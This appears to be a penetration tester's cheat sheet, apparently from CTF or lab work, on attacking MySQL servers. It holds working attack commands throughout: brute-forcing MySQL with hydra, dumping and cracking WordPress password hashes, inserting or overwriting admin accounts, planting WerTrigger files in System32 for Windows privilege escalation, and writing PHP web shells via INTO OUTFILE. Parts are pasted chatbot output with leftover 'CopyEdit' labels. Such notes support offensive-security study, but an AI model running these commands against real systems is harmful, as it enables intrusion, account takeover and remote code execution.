
## Write Priv for Windows Priv ESC
Now, we are going to use the Privileged Write to move all of these files to C:\windows\system32 
using MySQL.

```
select load_file('C:\\xampp\\htdocs\\phoneinfo.dll') into dumpfile 'C:\\Windows\\system32\\phoneinfo.dll';  
select load_file('C:\\xampp\\htdocs\\Report.wer') into dumpfile 'C:\\Windows\\system32\\Report.wer';  
select load_file('C:\\xampp\\htdocs\\WerTrigger.exe') into dumpfile 'C:\\Windows\\system32\\WerTrigger.exe';

```

### Bruteforce
```
hydra -l root -P /usr/share/wordlists/rockyou.txt 192.168.218.88 mysql -v
```

```
mysql -h 10.10.10.239
```

```
which mysql
```

--ssl-mode=DISABLED

****
## Login with the WordPress DB creds

Try this:

bash

CopyEdit

`mysql -u wordpress -p`

It will prompt:

yaml

CopyEdit

`Enter password:`

Type:

nginx

CopyEdit

`lolyisabeautifulgirl`

Then you’ll be in the MySQL CLI as the `wordpress` user.

---

## 🧠 Once Inside MySQL

Run:

sql

CopyEdit

`SHOW DATABASES; 
USE wordpress; 
SHOW TABLES; 
SHOW COLUMNS FROM creds;
SELECT * FROM creds;
SELECT user_login, user_pass FROM wp_users;`


You’ll get results like:

nginx

CopyEdit

`admin : $P$BqjzkQ1YuLHE0Yh3wglz06CI9UUMa.0`

---

## 🔓 Crack the WordPress Hash

Save it to a file like `hash.txt`:

text

CopyEdit

`admin:$P$BqjzkQ1YuLHE0Yh3wglz06CI9UUMa.0`

Then use:

bash

CopyEdit

`john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

Or for better speed:

bash

CopyEdit

`hashcat -m 400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt`

Hash type `-m 400` = WordPress (MD5 PHPass)



#### Update Password (if root access)

```
INSERT INTO wp_users(ID,user_login,user_pass) VALUES(3,"cristiano" ,MD5("password" ));
```

check critano password and use that for admin
```
update wp_users set user_pass="[[Password]]" where ID=1;
```


## Mysql

```
SELECT "<?php system($_GET['cmd']); ?>" 
INTO OUTFILE '/var/www/html/phpmyadmin/shell.php';
```

```
SELECT "<?php system($_GET['cmd']); ?>" 
INTO OUTFILE '/var/www/html/shell.php';
```

